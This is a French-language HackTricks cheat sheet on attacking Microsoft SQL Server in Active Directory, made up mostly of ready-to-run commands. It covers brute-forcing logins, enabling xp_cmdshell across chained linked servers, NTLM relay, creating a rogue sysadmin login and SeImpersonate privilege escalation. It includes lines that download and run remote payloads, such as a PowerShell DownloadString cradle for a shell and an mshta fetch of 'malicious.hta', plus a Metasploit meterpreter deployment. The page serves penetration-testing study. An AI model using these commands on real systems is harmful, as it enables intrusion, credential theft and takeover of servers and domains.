# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>Abus de MSSQL dans AD

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**Énumération / découverte de MSSQL**

### <span class="translation-source-anchor" id="interactive-mode-with-2-depth-level-of-impersonations"></span><span class="translation-source-anchor" id="executing-custom-assembly-on-the-current-server-with-windows-authentication-and-executing-hostname-command"></span><span class="translation-source-anchor" id="executing-custom-assembly-on-the-current-server-with-windows-authentication-and-executing-hostname-command-on-the-srv01-linked-server"></span><span class="translation-source-anchor" id="executing-the-hostname-command-using-stored-procedures-on-the-linked-srv01-server"></span><span class="translation-source-anchor" id="executing-the-hostname-command-using-stored-procedures-on-the-linked-srv01-server-with-sp_oacreate-method"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-the-srv01-server"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-chain-id-2e9a3696-d8c2-4edd-9bcc-2908414eeb25"></span><span class="translation-source-anchor" id="issuing-ntlm-relay-attack-on-the-local-server-with-custom-command"></span><span class="translation-source-anchor" id="executing-direct-query"></span><span class="translation-source-anchor" id="retrieving-password-from-the-linked-server-dc01"></span><span class="translation-source-anchor" id="execute-code-using-custom-assembly-on-the-linked-server-dc01"></span><span class="translation-source-anchor" id="bruteforce-using-tickets-hashes-and-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-hashes-and-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-tickets-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-passwords-against-the-hosts-listed-on-the-hoststxt"></span><span class="translation-source-anchor" id="bruteforce-using-hashes-against-the-hosts-listed-on-the-hoststxt"></span>Python

L’outil [MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) est basé sur Impacket. Il prend en charge l’authentification avec des tickets Kerberos et les attaques via des chaînes de serveurs liés.<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span><span class="translation-source-anchor" id="interactive-mode"></span>Énumération depuis le réseau sans session de domaine

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

Le module PowerShell [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) fournit des fonctions de découverte, d’audit et d’exploitation pour les environnements SQL Server.<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>Énumération depuis le réseau sans session de domaine

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>Énumération depuis l’intérieur du domaine

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="mssql-basic-abuse"></span>Abus basique de MSSQL

### <span class="translation-source-anchor" id="accès-à-la-db"></span><span class="translation-source-anchor" id="access-db"></span>Accès à la base de données

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### <span class="translation-source-anchor" id="mssql-rce"></span>RCE MSSQL

Il peut également être possible d’**exécuter des commandes** sur l’hôte MSSQL via `xp_cmdshell`.<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

Consultez la page mentionnée dans la **section suivante pour savoir comment procéder manuellement.**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>Astuces de base pour pirater MSSQL


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="mssql-trusted-links"></span>Liens de confiance MSSQL

Si une instance MSSQL fait confiance à une autre via une configuration de serveur lié, un utilisateur disposant d’autorisations suffisantes peut **utiliser cette relation de confiance pour exécuter des requêtes sur l’autre instance**. Ces liens peuvent être enchaînés, ce qui peut permettre d’atteindre un serveur mal configuré sur lequel l’utilisateur peut exécuter des commandes.<sup>[[3]](#references)</sup>

**Les liens entre les bases de données fonctionnent même au-delà des relations d’approbation entre forêts.**

### <span class="translation-source-anchor" id="powershell-abuse"></span>Abus de PowerShell

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

Un autre outil qui peut être utilisé est [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn) :<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

Vous pouvez facilement vérifier la présence de liens de confiance à l’aide de Metasploit.

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Metasploit tente d’exploiter uniquement la fonction `OPENQUERY()`. Si l’exécution de commandes via `OPENQUERY()` échoue, essayez **manuellement** la méthode `EXECUTE`, comme décrit ci-dessous.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="manual---openquery"></span>Manuel - Openquery()

Depuis **Linux**, vous pouvez obtenir un shell de console MSSQL avec **sqsh** et **mssqlclient.py.**

Depuis **Windows**, vous pouvez également trouver les liens et exécuter des commandes manuellement à l’aide d’un **client MSSQL tel que** [**HeidiSQL**](https://www.heidisql.com).<sup>[[7]](#references)</sup>

_Connexion avec l’authentification Windows :_

![Metasploit - Manuel - Openquery() : connexion avec l’authentification Windows](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="rechercher-les-liens-de-confiance"></span><span class="translation-source-anchor" id="find-trustable-links"></span>Trouver les liens de confiance

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![Manuel - Openquery() - Trouver des liens de confiance : EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>Exécuter des requêtes via un lien de confiance

Exécutez des requêtes via le lien (exemple : trouver d’autres liens dans la nouvelle instance accessible) :

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> Vérifiez où les guillemets doubles et simples sont utilisés ; il est important de les utiliser ainsi.

![Trouver des liens de confiance - Exécuter des requêtes dans un lien de confiance : Vérifiez où les guillemets doubles et simples sont utilisés ; il est important de les utiliser ainsi](<../../images/image (643).png>)

Vous pouvez continuer à parcourir manuellement ces chaînes de liens de confiance.

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

Si vous ne pouvez pas exécuter des actions telles que `exec xp_cmdshell` via `OPENQUERY()`, essayez la méthode `EXECUTE`.

### <span class="translation-source-anchor" id="manual---execute"></span>Manuel - EXECUTE

Vous pouvez également exploiter les liens approuvés à l’aide de `EXECUTE` :

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="élévation-de-privilèges-locale"></span><span class="translation-source-anchor" id="local-privilege-escalation"></span>Escalade locale de privilèges

Le **compte de service MSSQL** dispose souvent du droit utilisateur **`SeImpersonatePrivilege`**, qui permet au compte d’usurper l’identité d’un client après son authentification.

Une stratégie imaginée par de nombreux auteurs consiste à forcer un service SYSTEM à s’authentifier auprès d’un service malveillant ou d’intermédiaire (man-in-the-middle) créé par l’attaquant. Ce service malveillant peut alors usurper l’identité du service SYSTEM pendant qu’il tente de s’authentifier.

[SweetPotato](https://github.com/CCob/SweetPotato) regroupe plusieurs de ces techniques et peut être exécuté à l’aide de la commande `execute-assembly` de Beacon.<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="relais-ntlm-du-sccm-management-point-extraction-de-secrets-osd"></span><span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>Relais NTLM d’un point de gestion SCCM (extraction des secrets OSD)
Découvrez comment les rôles SQL par défaut des **points de gestion** SCCM peuvent être exploités pour extraire le compte d’accès réseau et les secrets des séquences de tâches directement depuis la base de données du site :

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – Serveurs liés (moteur de base de données)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Microsoft Learn – OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn – Option de configuration du serveur xp_cmdshell](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey – SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob – SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
